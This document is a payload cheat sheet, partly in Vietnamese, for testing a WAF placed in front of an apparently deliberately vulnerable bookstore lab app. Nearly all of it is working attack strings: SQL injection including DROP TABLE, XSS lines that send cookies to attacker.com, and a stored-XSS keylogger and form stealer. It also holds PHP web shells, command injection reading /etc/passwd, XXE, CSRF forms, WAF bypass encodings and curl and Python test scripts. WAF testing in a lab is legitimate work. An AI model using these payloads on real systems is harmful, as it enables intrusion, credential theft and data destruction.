# Attack Payloads for Testing VulnBookStore WAF

Tài liệu này cung cấp các payload để test hiệu quả của WAF và IDS/IPS.

## SQL Injection Payloads

### Basic SQLi

```sql
' OR '1'='1
' OR '1'='1'--
' OR '1'='1'/*
') OR ('1'='1
')) OR (('1'='1

" OR "1"="1
" OR "1"="1"--
" OR "1"="1"/*

' OR 1=1--
' OR 1=1#
' OR 1=1/*

admin'--
admin' #
admin'/*

' or 1=1--
" or 1=1--
or 1=1--
' or 'a'='a
" or "a"="a
') or ('a'='a
```

### Union-based SQLi

```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT NULL,NULL,NULL,NULL--
' UNION SELECT NULL,NULL,NULL,NULL,NULL--

' UNION SELECT username,password FROM users--
' UNION SELECT NULL,username,password,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM users--

' UNION SELECT table_name FROM information_schema.tables--
' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--

' UNION SELECT NULL,database(),user(),version(),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--
```

### Blind SQLi

```sql
# Time-based
' AND SLEEP(5)--
' AND BENCHMARK(5000000,MD5('test'))--
'; WAITFOR DELAY '00:00:05'--

# Boolean-based
' AND 1=1--
' AND 1=2--
' AND LENGTH(database())>5--
' AND ASCII(SUBSTRING(database(),1,1))>97--

# Error-based
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)y)--
```

### Stacked Queries

```sql
'; DROP TABLE books--
'; INSERT INTO users VALUES (999,'hacker','hacked','hacker@evil.com','Hacker','','','admin',NOW(),NULL)--
'; UPDATE users SET role='admin' WHERE username='user'--
'; DELETE FROM users WHERE id=3--
```

### Advanced SQLi

```sql
# Hex encoding bypass
' OR 0x31=0x31--

# Char encoding
' OR CHAR(49)=CHAR(49)--

# Comment tricks
'/**/OR/**/1=1--
'/*!OR*/1=1--

# Whitespace bypass
'OR'1'='1
'+OR+'1'='1
'%20OR%20'1'='1

# Case variations
' oR '1'='1
' Or '1'='1
' OR '1'='1
```

## XSS Payloads

### Basic XSS

```html
<script>alert('XSS')</script>
<script>alert(1)</script>
<script>alert(document.domain)</script>
<script>alert(document.cookie)</script>
<script>prompt('XSS')</script>
<script>confirm('XSS')</script>

<img src=x onerror=alert('XSS')>
<img src=x onerror=alert(1)>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>
<iframe src="javascript:alert('XSS')">
```

### Event Handler XSS

```html
<input onfocus=alert('XSS') autofocus>
<select onfocus=alert('XSS') autofocus>
<textarea onfocus=alert('XSS') autofocus>
<keygen onfocus=alert('XSS') autofocus>

<marquee onstart=alert('XSS')>
<div onmouseover=alert('XSS')>Hover me</div>
<a href="#" onclick=alert('XSS')>Click me</a>
```

### Advanced XSS

```html
# Encoding bypass
<script>alert(String.fromCharCode(88,83,83))</script>
<img src=x onerror="alert('XSS')">
<img src=x onerror='alert("XSS")'>

# Without script tags
<img src=/ onerror=alert(1)>
<svg/onload=alert(1)>
<marquee onstart=alert(1)>
<details open ontoggle=alert(1)>

# Polyglot
javascript:"/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><html  \" onmouseover=/*&lt;svg/*/onload=alert()//>

# Filter bypass
<scr<script>ipt>alert('XSS')</scr</script>ipt>
<<SCRIPT>alert('XSS');//<</SCRIPT>
<SCRIPT SRC=http://evil.com/xss.js></SCRIPT>

# With JS execution
<script>fetch('http://attacker.com/steal?c='+document.cookie)</script>
<script>new Image().src='http://attacker.com/log?c='+document.cookie</script>
<script>location='http://attacker.com/?c='+document.cookie</script>
```

### Stored XSS (for reviews)

```html
<script>
// Keylogger
document.addEventListener('keypress', function(e) {
    fetch('http://attacker.com/log?key=' + e.key);
});
</script>

<script>
// Form stealer
document.querySelectorAll('form').forEach(form => {
    form.addEventListener('submit', function(e) {
        e.preventDefault();
        fetch('http://attacker.com/steal', {
            method: 'POST',
            body: new URLSearchParams(new FormData(form))
        });
        form.submit();
    });
});
</script>

<script>
// Page defacement
document.body.innerHTML = '<h1>Hacked by XSS</h1>';
</script>
```

## Path Traversal Payloads

```
../
../../
../../../
../../../../

..\\
..\\..\\
..\\..\\..\\
..\\..\\..\\..\\

....//
....////
....\\\\

%2e%2e%2f
%2e%2e%2f%2e%2e%2f
%2e%2e%5c

..%252f
..%255c

..%c0%af
..%c1%9c
```

## Command Injection Payloads

```bash
; ls
| ls
|| ls
& ls
&& ls
` ls`
$(ls)

; cat /etc/passwd
| cat /etc/passwd
; id
; whoami
; uname -a

; sleep 5
| sleep 5

# URL encoded
%3B%20ls
%7C%20ls
%26%26%20ls
```

## Authentication Bypass Payloads

### Login forms

```
# Username field
admin'--
admin' #
admin'/*
' or 1=1--
' or '1'='1
admin' OR '1'='1
admin' OR 1=1--
' UNION SELECT 'admin','admin'--

# Both fields
Username: admin
Password: ' or '1'='1

Username: admin' OR '1'='1'--
Password: anything

Username: ' OR 1=1--
Password: ' OR 1=1--
```

## IDOR Payloads

```
# Order IDs
/order/1
/order/2
/order/100
/order/-1

# User manipulation
POST /profile/edit
user_id=1&full_name=Hacked

# Cart items
/cart/remove/1
/cart/remove/2
/cart/remove/99
```

## CSRF Payloads

### HTML Forms

```html
<!-- Delete book -->
<img src="http://target:8080/admin/books/delete/1">

<!-- Add to cart -->
<form action="http://target:8080/cart/add/1" method="POST">
    <input type="hidden" name="quantity" value="100">
</form>
<script>document.forms[0].submit()</script>

<!-- Change profile -->
<form action="http://target:8080/profile/edit" method="POST">
    <input type="hidden" name="user_id" value="1">
    <input type="hidden" name="role" value="admin">
    <input type="hidden" name="full_name" value="Hacked">
    <input type="hidden" name="email" value="hacked@evil.com">
</form>
<script>document.forms[0].submit()</script>
```

## Privilege Escalation Payloads

```
POST /profile/edit
user_id=2&role=admin&full_name=Normal%20User&email=user@test.com

POST /profile/edit
role=admin&full_name=Elevated%20User
```

## Brute Force Payloads

### Common passwords

```
123456
password
123456789
12345678
12345
1234567
password1
123123
1234567890
admin
admin123
password123
123
root
toor
qwerty
test
guest
```

### Username enumeration

```
admin
administrator
root
user
test
guest
demo
```

## File Upload Payloads (if implemented)

```php
# PHP shell
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_GET['cmd']); ?>

# Extension bypass
shell.php
shell.php.jpg
shell.php%00.jpg
shell.php;.jpg
shell.php%0a.jpg

# MIME type bypass
GIF89a
<?php system($_GET['cmd']); ?>
```

## XXE Payloads (XML External Entity)

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY xxe SYSTEM "http://attacker.com/evil.dtd">
]>
<root>&xxe;</root>
```

## NoSQL Injection (if NoSQL used)

```javascript
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": "admin", "password": {"$regex": ".*"}}
```

## LDAP Injection

```
*
*)(uid=*))(|(uid=*
admin*
admin)(|(password=*))
*)(objectClass=*
```

## Testing with cURL

### SQL Injection test

```bash
# Search with SQLi
curl "http://localhost:8080/search?q=' OR '1'='1"

# Login bypass
curl -X POST http://localhost:8080/login \
  -d "username=admin'--&password=anything"
```

### XSS test

```bash
# Reflected XSS
curl "http://localhost:8080/search?q=<script>alert('XSS')</script>"

# Stored XSS
curl -X POST http://localhost:8080/book/1/review \
  -b "session=..." \
  -d "rating=5&comment=<script>alert('XSS')</script>"
```

### IDOR test

```bash
# Access other user's orders
curl -b "session=..." http://localhost:8080/order/1
curl -b "session=..." http://localhost:8080/order/2
curl -b "session=..." http://localhost:8080/order/3
```

## Testing with Python

```python
import requests
import urllib.parse

# SQL Injection
payloads = [
    "' OR '1'='1",
    "' UNION SELECT NULL--",
    "admin'--"
]

for payload in payloads:
    url = f"http://localhost:8080/search?q={urllib.parse.quote(payload)}"
    response = requests.get(url)
    print(f"Payload: {payload}")
    print(f"Status: {response.status_code}")
    print(f"Blocked by WAF: {'403' in str(response.status_code)}")
    print("-" * 50)
```

## WAF Bypass Techniques

### Encoding

```
# URL encoding
%27%20OR%20%271%27%3D%271
%3Cscript%3Ealert(1)%3C/script%3E

# Double URL encoding
%2527%2520OR%2520%25271%2527%253D%25271

# HTML encoding
&#x27; OR &#x27;1&#x27;=&#x27;1

# Unicode encoding
\u0027 OR \u00271\u0027=\u00271
```

### Case variation

```sql
' oR '1'='1
' Or '1'='1
' OR '1'='1
' or '1'='1
```

### Comment insertion

```sql
'/**/OR/**/1=1--
'/*!OR*/1=1--
'/*comment*/OR/*comment*/1=1--
```

### Whitespace variations

```sql
'OR'1'='1
'+OR+'1'='1
'%09OR%091=1--
'%0aOR%0a1=1--
```

## Testing Checklist

- [ ] SQL Injection in search
- [ ] SQL Injection in login
- [ ] SQL Injection in category filter
- [ ] Reflected XSS in search
- [ ] Stored XSS in reviews
- [ ] IDOR in orders
- [ ] IDOR in cart
- [ ] CSRF in delete operations
- [ ] CSRF in profile edit
- [ ] Privilege escalation via role
- [ ] Brute force login
- [ ] Path traversal
- [ ] Command injection
- [ ] Authentication bypass

## Expected WAF Behavior

### Should Block:
- SQL injection patterns
- XSS payloads with script tags
- Path traversal attempts
- Command injection
- Excessive login attempts (rate limit)
- Known malicious patterns

### May Allow (depending on config):
- Simple HTML without scripts
- Encoded but non-malicious input
- Normal user behavior
- Legitimate special characters
- Educational bypass with special user-agent

## Monitoring WAF Logs

```bash
# Watch ModSecurity logs
docker-compose exec waf tail -f /var/log/modsecurity/audit.log

# Watch Nginx access logs
docker-compose exec waf tail -f /var/log/nginx/modsec_access.log

# Filter for blocked requests
docker-compose exec waf grep "403" /var/log/nginx/modsec_access.log
```

## Safe Testing Practices

1. **Use isolated environment**: Never test on production
2. **Document tests**: Keep records of what you tested
3. **Incremental testing**: Start with simple payloads
4. **Monitor logs**: Watch WAF response in real-time
5. **Vary payloads**: Try different encodings and techniques
6. **Test both directions**: Direct access (port 5000) vs WAF (port 8080)
7. **Adjust WAF rules**: Fine-tune based on test results
